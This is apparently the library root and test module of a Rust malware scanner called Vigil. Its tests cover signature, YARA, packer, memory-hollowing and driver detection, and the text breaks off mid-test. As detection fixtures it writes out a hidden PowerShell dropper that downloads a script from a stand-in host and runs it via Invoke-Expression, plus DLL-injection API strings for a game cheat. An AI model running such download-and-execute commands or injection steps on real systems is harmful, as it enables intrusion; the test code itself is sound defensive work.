pub mod allowlist;
pub mod archive;
pub mod authenticode;
pub mod behavior;
pub mod cache;
pub mod deletion;
pub mod diag;
pub mod drivers;
pub mod elevation;
pub mod etw;
pub mod forensics;
pub mod integrity;
pub mod java_runtime;
pub mod remediation;
pub mod memory;
pub mod msix;
pub mod watch;
pub mod guard;
pub mod hashes;
pub mod history;
pub mod lineage;
pub mod models;
pub mod pe;
pub mod proc;
pub mod quarantine;
pub mod report;
pub mod reputation;
pub mod resources;
pub mod rules;
pub mod scan_control;
pub mod scanner;
pub mod schedule;
pub mod secrets;
pub mod settings;
pub mod selfguard;
pub mod severity;
pub mod startup;
pub mod updater;
pub mod yara;
mod yara_cond;

#[cfg(test)]
mod tests {
    use crate::history::ScanHistoryStore;
    use crate::models::{ClassificationKind, ScanStatus, SeverityLevel};
    use crate::pe::parse_pe;
    use crate::quarantine::{sha256_hex, QuarantineVault};
    use crate::rules::EICAR_SIGNATURE;
    use crate::scanner::{run_scan, ScanOptions};
    use std::fs;
    use std::sync::atomic::AtomicBool;
    use std::sync::Arc;
    use tempfile::tempdir;

    /// Construct a valid minimal PE64 binary with a custom section name and high-entropy payload.
    fn build_synthetic_pe(section_name: &[u8; 8], payload: &[u8]) -> Vec<u8> {
        let mut buf = vec![0u8; 0x200];
        // DOS header
        buf[0..2].copy_from_slice(b"MZ");
        buf[0x3C..0x40].copy_from_slice(&0x80u32.to_le_bytes());

        // PE signature at 0x80
        buf[0x80..0x84].copy_from_slice(b"PE\0\0");
        // COFF header at 0x84 (20 bytes)
        buf[0x84..0x86].copy_from_slice(&0x8664u16.to_le_bytes()); // Machine: AMD64
        buf[0x86..0x88].copy_from_slice(&1u16.to_le_bytes()); // NumberOfSections: 1
        buf[0x94..0x96].copy_from_slice(&0xF0u16.to_le_bytes()); // SizeOfOptionalHeader: 240
        buf[0x96..0x98].copy_from_slice(&0x0022u16.to_le_bytes()); // Characteristics: EXECUTABLE_IMAGE

        // Optional header PE32+ at 0x98
        buf[0x98..0x9A].copy_from_slice(&0x20Bu16.to_le_bytes()); // Magic PE32+
        buf[0xA8..0xAC].copy_from_slice(&0x1000u32.to_le_bytes()); // AddressOfEntryPoint

        // Section header at 0x98 + 0xF0 = 0x188 (40 bytes)
        let sec_off = 0x188;
        buf[sec_off..sec_off + 8].copy_from_slice(section_name);
        let raw_size = payload.len() as u32;
        let raw_offset = 0x200u32;
        buf[sec_off + 8..sec_off + 12].copy_from_slice(&raw_size.to_le_bytes()); // VirtualSize
        buf[sec_off + 12..sec_off + 16].copy_from_slice(&0x1000u32.to_le_bytes()); // VirtualAddress
        buf[sec_off + 16..sec_off + 20].copy_from_slice(&raw_size.to_le_bytes()); // SizeOfRawData
        buf[sec_off + 20..sec_off + 24].copy_from_slice(&raw_offset.to_le_bytes()); // PointerToRawData
        // Characteristics: CODE | EXECUTE | READ | WRITE (RWX)
        buf[sec_off + 36..sec_off + 40].copy_from_slice(&0xE000_0020u32.to_le_bytes());

        buf.extend_from_slice(payload);
        buf
    }

    /// Deterministic pseudo-random bytes with high Shannon entropy (~7.95/8.0).
    fn high_entropy_bytes(len: usize) -> Vec<u8> {
        let mut out = Vec::with_capacity(len);
        let mut state: u64 = 0x9E37_79B9_7F4A_7C15;
        for _ in 0..len {
            state ^= state << 13;
            state ^= state >> 7;
            state ^= state << 17;
            out.push((state & 0xFF) as u8);
        }
        out
    }

    #[test]
    fn full_scan_classifies_all_three_categories_and_ignores_clean_files() {
        let dir = tempdir().unwrap();
        let root = dir.path();

        // 1. Clean files
        fs::write(root.join("readme.txt"), "Hello Vigil! This is a clean document.").unwrap();
        fs::write(root.join("notes.json"), r#"{"status":"clean","count":42}"#).unwrap();

        // 2. Malicious fixture (EICAR)
        let eicar_path = root.join("eicar_test.com");
        fs::write(&eicar_path, *EICAR_SIGNATURE).unwrap();

        // 3. Malicious PowerShell dropper fixture in a Temp-like subfolder
        let temp_sub = root.join("AppData").join("Local").join("Temp");
        fs::create_dir_all(&temp_sub).unwrap();
        let ps_dropper = temp_sub.join("update_helper.ps1");
        fs::write(
            &ps_dropper,
            "powershell.exe -WindowStyle Hidden -EncodedCommand AAA; (New-Object Net.WebClient).DownloadString('https://example.invalid/p.ps1') | Invoke-Expression",
        )
        .unwrap();

        // 4. Cheat Loader fixture (DLL injector targeting game process)
        let cheat_path = root.join("cs2_loader.exe");
        let cheat_payload = b"OpenProcess VirtualAllocEx WriteProcessMemory CreateRemoteThread cs2.exe EasyAntiCheat ManualMap aimbot wallhack";
        let cheat_pe = build_synthetic_pe(b".text\0\0\0", cheat_payload);
        fs::write(&cheat_path, &cheat_pe).unwrap();

        // 5. Obfuscated / Packed fixture (Themida section + high-entropy payload)
        let themida_path = root.join("protected_stub.exe");
        let mut themida_payload = high_entropy_bytes(4096);
        themida_payload.extend_from_slice(b"Oreans Technologies Themida");
        let themida_pe = build_synthetic_pe(b".themida", &themida_payload);
        let parsed = parse_pe(&themida_pe).expect("synthetic PE must parse");
        assert_eq!(parsed.sections[0].name, ".themida");
        assert!(parsed.sections[0].entropy > 7.2);
        fs::write(&themida_path, &themida_pe).unwrap();

        let mut progress_events = 0usize;
        let options = ScanOptions::for_folder(root, vec![]);
        let record = run_scan(&options, Arc::new(AtomicBool::new(false)), |_| {
            progress_events += 1;
        });

        assert_eq!(record.status, ScanStatus::Completed);
        assert_eq!(record.files_scanned, 6);
        assert_eq!(record.threats_found, 4);
        assert!(progress_events >= 6);

        // Verify every detection has classification, confidence, severity + reasoning, and resource access
        let mut saw_malicious = false;
        let mut saw_cheat = false;
        let mut saw_packed = false;

        for det in &record.detections {
            assert!(det.classification.confidence >= 50);
            assert!(!det.classification.matched_indicators.is_empty());
            assert!(!det.severity_reasoning.summary.is_empty());
            assert_eq!(
                det.severity_reasoning.signature_confidence.weight_pct
                    + det.severity_reasoning.behavior_risk.weight_pct
                    + det.severity_reasoning.file_location_risk.weight_pct,
                100
            );
            assert!(!det.resource_access.can_access.is_empty());
            assert!(!det.resource_access.observation_note.is_empty());
            assert!(!det.quarantined, "Scanner must never auto-delete/auto-quarantine");

            match det.classification.kind {
                ClassificationKind::Malicious => saw_malicious = true,
                ClassificationKind::CheatLoader => saw_cheat = true,
                ClassificationKind::ObfuscatedPacked => {
                    saw_packed = true;
                    assert!(
                        det.classification
                            .family
                            .as_deref()
                            .unwrap_or("")
                            .contains("Themida")
                    );
                }
            }
        }

        assert!(saw_malicious, "Expected Malicious detection");
        assert!(saw_cheat, "Expected CheatLoader detection");
        assert!(saw_packed, "Expected ObfuscatedPacked (Themida) detection");

        // Verify location risk boosts Temp dropper severity
        let dropper_det = record
            .detections
            .iter()
            .find(|d| d.file_name == "update_helper.ps1")
            .unwrap();
        assert!(dropper_det.severity_reasoning.file_location_risk.score >= 70);
        assert!(matches!(
            dropper_det.severity,
            SeverityLevel::High | SeverityLevel::Critical
        ));
    }

    #[test]
    fn quarantine_neutralizes_and_restores_byte_for_byte() {
        let dir = tempdir().unwrap();
        let target_file = dir.path().join("nested").join("suspect.bin");
        fs::create_dir_all(target_file.parent().unwrap()).unwrap();
        let original_bytes = EICAR_SIGNATURE.to_vec();
        let expected_sha = sha256_hex(&original_bytes);
        fs::write(&target_file, &original_bytes).unwrap();

        let vault = QuarantineVault::new(dir.path().join("vault")).unwrap();
        let entry = vault
            .quarantine_file(
                &target_file,
                "Malicious (EICAR Test Signature)",
                SeverityLevel::High,
                "Test quarantine entry",
            )
            .unwrap();

        // Original file removed from original location
        assert!(!target_file.exists());
        assert_eq!(entry.original_sha256, expected_sha);

        // Vault file exists and does NOT contain raw EICAR bytes (neutralized)
        let vault_bytes = fs::read(vault.vault_dir().join(&entry.vault_file_name)).unwrap();
        assert!(!vault_bytes
            .windows(EICAR_SIGNATURE.len())
            .any(|w| w == *EICAR_SIGNATURE));

        // Listed in manifest
        assert_eq!(vault.list().unwrap().len(), 1);

        // Restore cleanly to original path
        let restored = vault.restore(&entry.id).unwrap();
        assert!(restored.sha256_verified);
        assert_eq!(restored.bytes_restored, original_bytes.len() as u64);
        assert!(target_file.exists());
        let restored_bytes = fs::read(&target_file).unwrap();
        assert_eq!(restored_bytes, original_bytes);
        assert_eq!(sha256_hex(&restored_bytes), expected_sha);

        // Removed from manifest after restore
        assert!(vault.list().unwrap().is_empty());
    }

    #[test]
    fn scan_history_persists_and_tracks_quarantine_state() {
        let dir = tempdir().unwrap();
        let scan_dir = dir.path().join("scan_target");
        fs::create_dir_all(&scan_dir).unwrap();
        let sample = scan_dir.join("eicar.txt");
        fs::write(&sample, *EICAR_SIGNATURE).unwrap();

        let store = ScanHistoryStore::new(dir.path().join("data")).unwrap();
        let record = run_scan(
            &ScanOptions::for_folder(&scan_dir, vec![]),
            Arc::new(AtomicBool::new(false)),
            |_| {},
        );
        let scan_id = record.id.clone();
        store.save_record(record).unwrap();

        let loaded = store.get(&scan_id).unwrap().expect("saved scan must load");
        assert_eq!(loaded.files_scanned, 1);
        assert_eq!(loaded.threats_found, 1);
        assert!(!loaded.detections[0].quarantined);

        store
            .mark_quarantined(&sample.to_string_lossy(), Some("q-123".to_string()))
            .unwrap();
        let updated = store.get(&scan_id).unwrap().unwrap();
        assert!(updated.detections[0].quarantined);
        assert_eq!(updated.detections[0].quarantine_id.as_deref(), Some("q-123"));
    }

    #[test]
    fn scanner_excludes_quarantine_vault_directory() {
        let dir = tempdir().unwrap();
        let scan_root = dir.path();
        let suspect = scan_root.join("eicar.com");
        fs::write(&suspect, *EICAR_SIGNATURE).unwrap();

        let vault_dir = scan_root.join("quarantine-vault");
        let vault = QuarantineVault::new(&vault_dir).unwrap();
        vault
            .quarantine_file(&suspect, "Malicious", SeverityLevel::High, "EICAR test")
            .unwrap();

        let opts = ScanOptions::for_folder(scan_root, vec![vault_dir]);
        let record = run_scan(&opts, Arc::new(AtomicBool::new(false)), |_| {});
        assert_eq!(record.status, ScanStatus::Completed);
        assert_eq!(record.threats_found, 0);
    }

    #[test]
    fn scan_cancellation_stops_cleanly() {
        let dir = tempdir().unwrap();
        fs::write(dir.path().join("a.txt"), "clean").unwrap();
        let cancel = Arc::new(AtomicBool::new(true));
        let opts = ScanOptions::for_folder(dir.path(), vec![]);
        let record = run_scan(&opts, cancel, |_| {});
        assert_eq!(record.status, ScanStatus::Cancelled);
        assert_eq!(record.files_scanned, 0);
    }

    #[test]
    fn severity_reflects_file_location_risk() {
        use crate::severity::compute_severity;
        use std::path::Path;

        let (sys_sev, sys_reason) = compute_severity(
            ClassificationKind::Malicious,
            85,
            &[],
            Path::new(r"C:\Windows\System32\dropper.exe"),
        );
        let (user_sev, user_reason) = compute_severity(
            ClassificationKind::Malicious,
            85,
            &[],
            Path::new(r"C:\Projects\sample.exe"),
        );

        assert!(sys_reason.file_location_risk.score > user_reason.file_location_risk.score);
        assert!(sys_reason.composite_score > user_reason.composite_score);
        assert!(sys_sev >= user_sev);
    }

    #[test]
    fn yara_rule_matches_text_hex_regex_and_pe_header() {
        use crate::yara::YaraEngine;
        let dir = tempdir().unwrap();
        let rules_dir = dir.path().join("rules");
        fs::create_dir_all(&rules_dir).unwrap();
        fs::write(
            rules_dir.join("custom.yar"),
            r#"
rule Custom_Beacon_PE {
    meta:
        description = "Detects custom C2 beacon marker in PE"
        classification = "malicious"
    strings:
        $a = "VIGIL_TEST_BEACON" nocase ascii
        $b = { 4D 5A ?? 00 }
        $c = /c2-node-[0-9]{2}\.invalid/i
    condition:
        uint16(0) == 0x5A4D and filesize < 1MB and 2 of them
}
"#,
        )
        .unwrap();

        let engine = Arc::new(YaraEngine::load_from_folders(&[
            rules_dir.to_string_lossy().to_string(),
        ]));
        assert_eq!(engine.rules.len(), 1);
        assert!(engine.errors.is_empty());

        let pe = build_synthetic_pe(b".text\0\0\0", b"hello vigil_test_beacon c2-node-42.invalid");
        let sample = dir.path().join("beacon.exe");
        fs::write(&sample, &pe).unwrap();

        let mut opts = ScanOptions::for_folder(&sample, vec![]);
        opts.yara_engine = Some(engine);
        let rec = run_scan(&opts, Arc::new(AtomicBool::new(false)), |_| {});
        assert_eq!(rec.threats_found, 1);
        assert!(rec.detections[0]
            .classification
            .yara_rules
            .contains(&"Custom_Beacon_PE".to_string()));
    }

    #[test]
    fn allowlist_suppresses_known_safe_hash() {
        use crate::allowlist::AllowlistStore;
        let dir = tempdir().unwrap();
        let sample = dir.path().join("eicar_safe.com");
        fs::write(&sample, *EICAR_SIGNATURE).unwrap();
        let hash = sha256_hex(*EICAR_SIGNATURE);

        let store = AllowlistStore::new(dir.path().join("data")).unwrap();
        let entry = store
            .add(hash, None, "eicar_safe.com".to_string(), "Approved test file".to_string())
            .unwrap();
        let entries = store.list().unwrap();
        assert_eq!(entries.len(), 1);

        let mut opts = ScanOptions::for_folder(&sample, vec![]);
        opts.allowlist = entries;
        let rec = run_scan(&opts, Arc::new(AtomicBool::new(false)), |_| {});
        assert_eq!(rec.threats_found, 0);
        assert_eq!(rec.suppressed_count, 1);

        assert!(store.remove(&entry.id).unwrap());
        assert!(store.list().unwrap().is_empty());
    }

    #[test]
    fn authenticode_modifier_lowers_severity_for_trusted_signature() {
        use crate::authenticode::inspect_pe_signature_bytes;
        use crate::models::{AuthenticodeInfo, SignatureStatus};
        use crate::severity::compute_severity_with_signature;
        use std::path::Path;

        // Build synthetic PE with embedded Security Directory certificate containing CN=Trusted Publisher
        let mut pe = build_synthetic_pe(b".text\0\0\0", b"hello world");
        let cert_off = pe.len() as u32;
        let cert_blob = b"\x20\x00\x00\x00\x00\x02\x02\x00CN=Vigil Trusted Publisher, O=Vigil Labs";
        let cert_len = cert_blob.len() as u32;
        // PE32+ Data Directory #4 (Security Directory) is at opt_off (0x98) + 112 + 4*8 = 0x128
        pe[0x128..0x12C].copy_from_slice(&cert_off.to_le_bytes());
        pe[0x12C..0x130].copy_from_slice(&cert_len.to_le_bytes());
        pe.extend_from_slice(cert_blob);

        let parsed_sig = inspect_pe_signature_bytes(&pe);
        assert_eq!(parsed_sig.status, SignatureStatus::SignedUnverified);
        assert_eq!(parsed_sig.signer.as_deref(), Some("Vigil Trusted Publisher"));

        let unsigned_info = AuthenticodeInfo {
            status: SignatureStatus::Unsigned,
            signer: None,
            detail: "Unsigned".to_string(),
            severity_modifier: 0,
        };
        let trusted_info = AuthenticodeInfo {
            status: SignatureStatus::Trusted,
            signer: Some("Microsoft Corporation".to_string()),
            detail: "Trusted".to_string(),
            severity_modifier: -15,
        };

        let (_, r_unsigned) = compute_severity_with_signature(
            ClassificationKind::ObfuscatedPacked,
            80,
            &[],
            Path::new("C:\\Users\\April\\Downloads\\tool.exe"),
            &unsigned_info,
        );
        let (_, r_trusted) = compute_severity_with_signature(
            ClassificationKind::ObfuscatedPacked,
            80,
            &[],
            Path::new("C:\\Users\\April\\Downloads\\tool.exe"),
            &trusted_info,
        );

        assert_eq!(r_trusted.authenticode_modifier, -15);
        assert!(r_trusted.composite_score < r_unsigned.composite_score);
    }

    #[test]
    fn quick_mode_targets_include_downloads_temp_and_startup() {
        use crate::scanner::default_quick_scan_targets;
        let dir = tempdir().unwrap();
        fs::create_dir_all(dir.path().join("Downloads")).unwrap();
        fs::create_dir_all(dir.path().join("AppData/Local/Temp")).unwrap();
        let targets = default_quick_scan_targets(Some(dir.path()));
        assert!(targets.iter().any(|p| p.ends_with("Downloads")));
        assert!(targets.iter().any(|p| p.ends_with("Temp")));
    }

    #[test]
    fn archive_scanning_zip_bomb_guard_and_whole_archive_quarantine_restore() {
        use crate::archive::{build_zip_archive, inspect_archive};
        let dir = tempdir().unwrap();

        // 1. ZIP containing a cheat loader PE
        let cheat_pe = build_synthetic_pe(
            b".text\0\0\0",
            b"OpenProcess VirtualAllocEx WriteProcessMemory CreateRemoteThread cs2.exe EasyAntiCheat aimbot",
        );
        let zip_bytes = build_zip_archive(&[("inner/loader.exe", &cheat_pe)]);
        let zip_path = dir.path().join("bundle.zip");
        fs::write(&zip_path, &zip_bytes).unwrap();
        let orig_zip_sha = sha256_hex(&zip_bytes);

        let opts = ScanOptions::for_folder(dir.path(), vec![]);
        let rec = run_scan(&opts, Arc::new(AtomicBool::new(false)), |_| {});
        assert_eq!(rec.threats_found, 1);
        let det = &rec.detections[0];
        assert!(det.file_path.contains("bundle.zip > inner/loader.exe"));
        assert_eq!(
            det.archive_path.as_deref(),
            Some(zip_path.to_string_lossy().as_ref())
        );

        // Quarantine the outer archive, then restore byte-for-byte
        let vault = QuarantineVault::new(dir.path().join("vault")).unwrap();
        let q_target = det.archive_path.as_deref().unwrap();
        let q_entry = vault
            .quarantine_file(
                std::path::Path::new(q_target),
                "Cheat Loader",
                det.severity,
                &det.description,
            )
            .unwrap();
        assert!(!zip_path.exists());
        let restored = vault.restore(&q_entry.id).unwrap();
        assert!(restored.sha256_verified);
        assert_eq!(sha256_hex(&fs::read(&zip_path).unwrap()), orig_zip_sha);

        // 2. Zip-bomb guard: 2 MB of zeros compresses to ~2 KB (> 100:1 ratio)
        let zeros = vec![0u8; 2 * 1024 * 1024];
        let bomb_zip = build_zip_archive(&[("bomb.bin", &zeros)]);
        let out = inspect_archive(std::path::Path::new("bomb.zip"), &bomb_zip);
        assert!(out.members.is_empty());
        assert!(out.notices.iter().any(|n| n.status == "zip_bomb_blocked"));
    }

    #[test]
    fn report_generation_outputs_valid_html_and_pdf() {
        use crate::report::{generate_html_report, generate_pdf_report};
        let dir = tempdir().unwrap();
        fs::write(dir.path().join("eicar.com"), *EICAR_SIGNATURE).unwrap();
        let mut opts = ScanOptions::for_folder(dir.path(), vec![]);
        opts.include_startup_audit = true;
        opts.startup_sandbox_root = Some(dir.path().to_path_buf());
        let rec = run_scan(&opts, Arc::new(AtomicBool::new(false)), |_| {});

        let html = generate_html_report(&rec);
        assert!(html.contains("Vigil Scan Report"));
        assert!(html.contains("eicar.com"));
        assert!(html.contains("Startup / Persistence Audit"));

        let pdf = generate_pdf_report(&rec);
        assert!(pdf.starts_with(b"%PDF-1.4"));
        assert!(pdf.windows(5).any(|w| w == b"%%EOF"));
    }

    #[test]
    fn schedule_persistence_and_next_run_math() {
        use crate::models::ScheduleFrequency;
        use crate::schedule::{compute_next_run, ScheduleStore};
        use chrono::{TimeZone, Utc};

        let now = Utc.with_ymd_and_hms(2026, 12, 28, 15, 0, 0).unwrap(); // Monday
        let daily_same_day = compute_next_run(ScheduleFrequency::Daily, "18:30", None, None, now).unwrap();
        assert_eq!(daily_same_day, Utc.with_ymd_and_hms(2026, 12, 28, 18, 30, 0).unwrap());

        let daily_next_day = compute_next_run(ScheduleFrequency::Daily, "09:00", None, None, now).unwrap();
        assert_eq!(daily_next_day, Utc.with_ymd_and_hms(2026, 12, 29, 9, 0, 0).unwrap());

        let weekly = compute_next_run(ScheduleFrequency::Weekly, "10:00", Some(3), None, now).unwrap(); // Wednesday
        assert_eq!(weekly, Utc.with_ymd_and_hms(2026, 12, 30, 10, 0, 0).unwrap());

        let monthly = compute_next_run(ScheduleFrequency::Monthly, "08:00", None, Some(15), now).unwrap();
        assert_eq!(monthly, Utc.with_ymd_and_hms(2027, 1, 15, 8, 0, 0).unwrap());

        let dir = tempdir().unwrap();
        let store = ScheduleStore::new(dir.path()).unwrap();
        let created = store
            .create(
                "Morning Quick Scan".to_string(),
                ScheduleFrequency::Daily,
                "07:30".to_string(),
                None,
                None,
                "quick".to_string(),
                None,
                true,
            )
            .unwrap();
        assert!(created.task_registered);
        assert_eq!(store.list().unwrap().len(), 1);
        store.record_run(&created.id, "0 threats found".to_string()).unwrap();
        assert_eq!(
            store.list().unwrap()[0].last_result.as_deref(),
            Some("0 threats found")
        );
        assert!(store.delete(&created.id).unwrap());
        assert!(store.list().unwrap().is_empty());
    }

    #[test]
    fn startup_audit_flags_suspicious_fixtures() {
        use crate::startup::{evaluate_startup_entry, RawStartupEntry};
        let dir = tempdir().unwrap();
        let temp_dir = dir.path().join("AppData/Local/Temp");
        fs::create_dir_all(&temp_dir).unwrap();
        let dropper = temp_dir.join("evil.ps1");
        fs::write(&dropper, "powershell -WindowStyle Hidden -EncodedCommand AAA").unwrap();

        let item = evaluate_startup_entry(RawStartupEntry {
            name: "SuspiciousTask".to_string(),
            source: "Scheduled Task".to_string(),
            command: format!("powershell.exe -WindowStyle Hidden -EncodedCommand AAA -File \"{}\"", dropper.to_string_lossy()),
            target_path: Some(dropper.to_string_lossy().to_string()),
        });
        assert!(item.suspicious);
        assert!(item.flags.iter().any(|f| f.contains("Encoded or hidden PowerShell")));
        assert!(item.flags.iter().any(|f| f.contains("Temp / AppData")));

        let missing = evaluate_startup_entry(RawStartupEntry {
            name: "Ghost".to_string(),
            source: "HKCU Run".to_string(),
            command: "C:\\Missing\\ghost.exe".to_string(),
            target_path: Some("C:\\Missing\\ghost.exe".to_string()),
        });
        assert!(missing.suspicious);
        assert!(!missing.target_exists);
        assert!(missing.flags.iter().any(|f| f.contains("missing on disk")));
    }

    #[test]
    fn reputation_parsers_handle_found_not_found_and_rate_limit_mocks() {
        use crate::reputation::{parse_malwarebazaar_response, parse_virustotal_response};

        let vt_ok = r#"{
            "data": {
                "attributes": {
                    "first_submission_date": 1700000000,
                    "last_analysis_stats": { "malicious": 48, "suspicious": 2, "undetected": 20, "harmless": 0 },
                    "popular_threat_classification": {
                        "suggested_threat_label": "trojan.redline/stealer",
                        "popular_threat_name": [{ "value": "redline" }]
                    }
                }
            }
        }"#;
        let r1 = parse_virustotal_response("abc123", 200, vt_ok);
        assert_eq!(r1.status, "found");
        assert_eq!(r1.detection_ratio.as_deref(), Some("48/70"));
        assert!(r1.family_names.iter().any(|f| f.contains("redline")));
        assert!(r1.first_seen.is_some());

        assert_eq!(parse_virustotal_response("abc", 404, "").status, "not_found");
        assert_eq!(parse_virustotal_response("abc", 429, "").status, "rate_limited");

        let mb_ok = r#"{
            "query_status": "ok",
            "data": [{ "signature": "AgentTesla", "tags": ["exe", "stealer"], "first_seen": "2026-01-12 08:15:00" }]
        }"#;
        let m1 = parse_malwarebazaar_response("abc123", 200, mb_ok);
        assert_eq!(m1.status, "found");
        assert!(m1.family_names.contains(&"AgentTesla".to_string()));
        assert_eq!(m1.first_seen.as_deref(), Some("2026-01-12 08:15:00"));

        let mb_nf = r#"{ "query_status": "hash_not_found" }"#;
        assert_eq!(parse_malwarebazaar_response("abc", 200, mb_nf).status, "not_found");
        assert_eq!(parse_malwarebazaar_response("abc", 429, "").status, "rate_limited");
    }

    #[test]
    fn memory_region_classification_detects_rwx_shellcode_pe_and_hollowing() {
        use crate::memory::{analyze_memory_region, MemoryRegionInput};

        // 1. Unbacked RWX region containing MZ/PE reflective header
        let reflective_pe = build_synthetic_pe(b".text\0\0\0", b"reflective_stub");
        let rwx = MemoryRegionInput {
            pid: 4242,
            process_name: "suspicious.exe".to_string(),
            base_address: 0x0000_7FF6_1000_0000,
            region_size: reflective_pe.len() as u64,
            protection: "PAGE_EXECUTE_READWRITE (RWX)".to_string(),
            is_executable: true,
            is_rwx: true,
            is_private: true,
            backing_path: None,
            bytes: reflective_pe,
            disk_image_bytes: None,
        };
        let det = analyze_memory_region(&rwx, None).expect("unbacked RWX PE must be flagged");
        assert!(det.memory_info.as_ref().unwrap().is_rwx);
        assert!(det.memory_info.as_ref().unwrap().is_unbacked);
        assert_eq!(det.severity_reasoning.file_location_risk.score, 92);

        // 2. Module hollowing (.text in memory differs from disk image)
        let disk_pe = build_synthetic_pe(b".text\0\0\0", &vec![0x90u8; 256]);
        let mem_pe = build_synthetic_pe(b".text\0\0\0", &vec![0xCCu8; 256]);
        let hollowed = MemoryRegionInput {
            pid: 5151,
            process_name: "svchost.exe".to_string(),
            base_address: 0x0000_7FF7_0000_0000,
            region_size: mem_pe.len() as u64,
            protection: "PAGE_EXECUTE_READ".to_string(),
            is_executable: true,
            is_rwx: false,
            is_private: false,
            backing_path: Some("C:\\Windows\\System32\\svchost.exe".to_string()),
            bytes: mem_pe,
            disk_image_bytes: Some(disk_pe),
        };
        let hdet = analyze_memory_region(&hollowed, None).expect("hollowed module must be flagged");
        assert!(hdet.memory_info.as_ref().unwrap().is_hollowed);
    }

    #[test]
    fn anticheat_and_protected_process_skip_rules() {
        use crate::memory::should_skip_process;

        // War Thunder aces.exe skipped by default when skip_anticheat = true
        let wt = should_skip_process("aces.exe", 9001, 100, &[], true, false);
        assert!(wt.is_some());
        assert!(wt.unwrap().contains("aces.exe"));

        // Overridable when skip_anticheat = false
        assert!(should_skip_process("aces.exe", 9001, 100, &[], false, false).is_none());

        // Process loading EasyAntiCheat module skipped
        let eac = should_skip_process(
            "game.exe",
            9002,
            100,
            &["EasyAntiCheat_EOS.dll".to_string()],
            true,
            false,
        );
        assert!(eac.is_some());

        // Vigil self and PPL always skipped even when skip_anticheat = false
        assert!(should_skip_process("Vigil.exe", 100, 100, &[], false, false).is_some());
        assert!(should_skip_process("lsaiso.exe", 500, 100, &[], false, true).is_some());
    }

    #[test]
    fn driver_audit_flags_loldrivers_unsigned_and_out_of_path() {
        use crate::drivers::{driver_item_to_detection, evaluate_driver_entry, LolDriversDb, RawDriverEntry};
        use crate::models::{AuthenticodeInfo, SignatureStatus};

        let db = LolDriversDb::load(None);
        assert!(db.status().entry_count >= 5);

        // 1. LOLDrivers match by SHA-256 (iqvw64e.sys)
        let lol = evaluate_driver_entry(
            RawDriverEntry {
                name: "renamed_drv.sys".to_string(),
                service_name: Some("kdmap".to_string()),
                file_path: Some("C:\\Windows\\Temp\\renamed_drv.sys".to_string()),
                is_loaded: true,
                synthetic_sha256: Some(
                    "7028199499b59546b315d23915a695537c2f9468941e35284e577952248101c1".to_string(),
                ),
                synthetic_signature: Some(AuthenticodeInfo {
                    status: SignatureStatus::Unsigned,
                    signer: None,
                    detail: "Unsigned".to_string(),
                    severity_modifier: 0,
                }),
            },
            &db,
        );
        assert!(lol.suspicious);
        assert!(lol.is_loldriver);
        assert!(lol.flags.iter().any(|f| f.contains("outside Windows")));
        assert!(lol.flags.iter().any(|f| f.contains("Unsigned")));
        let det = driver_item_to_detection(&lol).expect("flagged driver must emit Detection");
        assert!(det.driver_info.as_ref().unwrap().is_loaded);
        assert!(det.driver_info.as_ref().unwrap().is_loldriver);
    }

    #[test]
    fn safe_file_baseline_and_drift_detection_covers_all_fields() {
        use crate::allowlist::{diff_safe_file_baseline, AllowlistStore};
        use crate::models::{SafeFileBaseline, SignatureStatus};

        let base = SafeFileBaseline {
            sha256: "aaaa".to_string(),
            file_size: 100,
            mtime: Some("2026-12-01T00:00:00Z".to_string()),
            last_accessed: Some("2026-12-01T00:00:00Z".to_string()),
            zone_identifier: Some("[ZoneTransfer]\nZoneId=3".to_string()),
            capabilities: vec!["Filesystem: User Files".to_string()],
            signature_status: SignatureStatus::Trusted,
            signer: Some("Trusted Corp".to_string()),
            yara_rules: vec![],
            in_startup: false,
            startup_sources: vec![],
            prefetch_run_count: Some(2),
            prefetch_last_run: Some("2026-12-01T00:00:00Z".to_string()),
            captured_at: "2026-12-01T00:00:00Z".to_string(),
        };

        let mutated = SafeFileBaseline {
            sha256: "bbbb".to_string(),
            file_size: 200,
            mtime: Some("2026-12-28T00:00:00Z".to_string()),
            last_accessed: Some("2026-12-28T00:00:00Z".to_string()),
            zone_identifier: Some("[ZoneTransfer]\nZoneId=4".to_string()),
            capabilities: vec![
                "Filesystem: User Files".to_string(),
                "Network: Outbound Sockets".to_string(),
            ],
            signature_status: SignatureStatus::Unsigned,
            signer: None,
            yara_rules: vec!["Custom_Beacon".to_string()],
            in_startup: true,
            startup_sources: vec!["RunKey".to_string()],
            prefetch_run_count: Some(5),
            prefetch_last_run: Some("2026-12-28T00:00:00Z".to_string()),
            captured_at: "2026-12-28T00:00:00Z".to_string(),
        };

        let diffs = diff_safe_file_baseline(&base, &mutated, true, Some("Running as PID 999"));
        let fields: Vec<&str> = diffs.iter().map(|d| d.field.as_str()).collect();
        assert!(fields.contains(&"SHA-256 Hash"));
        assert!(fields.contains(&"Capabilities / Imports"));
        assert!(fields.contains(&"YARA / Signature Hits"));
        assert!(fields.contains(&"Authenticode Signature"));
        assert!(fields.contains(&"Startup / Persistence"));
        assert!(fields.contains(&"Active Process / Memory"));
        assert!(!fields.contains(&"Prefetch Run Count"), "running a safe file is not drift");
        let mut atime_only = base.clone();
        atime_only.last_accessed = Some("2026-12-29T23:54:27Z".to_string());
        assert!(diff_safe_file_baseline(&base, &atime_only, false, None).is_empty(), "Last Access Time is not drift");
        assert!(fields.contains(&"Zone.Identifier (MOTW)"));

        // End-to-end baseline creation, file modification, drift detection, and update_baseline
        let dir = tempdir().unwrap();
        let fpath = dir.path().join("tool.txt");
        fs::write(&fpath, "original safe content").unwrap();
        let store = AllowlistStore::new(dir.path().join("data")).unwrap();
        let entry = store
            .add_with_baseline(
                sha256_hex(b"original safe content"),
                Some(fpath.to_string_lossy().to_string()),
                "tool.txt".to_string(),
                "Trusted utility".to_string(),
                None,
                &[],
            )
            .unwrap();
        assert!(entry.baseline.is_some());

        // Modify file on disk
        fs::write(&fpath, "modified suspicious content").unwrap();
        let drifts = store.recheck_all(None, &[], &[]).unwrap();
        assert_eq!(drifts.len(), 1);
        assert!(drifts[0].previously_marked_safe);
        assert!(!drifts[0].quarantined, "Must never auto-delete/quarantine");
        // Still on allowlist until user explicitly removes
        assert_eq!(store.list().unwrap().len(), 1);
        assert!(store.list().unwrap()[0].changed_since_baseline);

        // User chooses "Keep safe (update baseline)"
        let updated = store.update_baseline(&entry.id, None, &[]).unwrap();
        assert!(!updated.changed_since_baseline);
        assert!(store.recheck_all(None, &[], &[]).unwrap().is_empty());
    }

    #[test]
    fn watch_mode_debounce_drift_alert_and_downloads_scan_never_auto_quarantines() {
        use crate::allowlist::AllowlistStore;
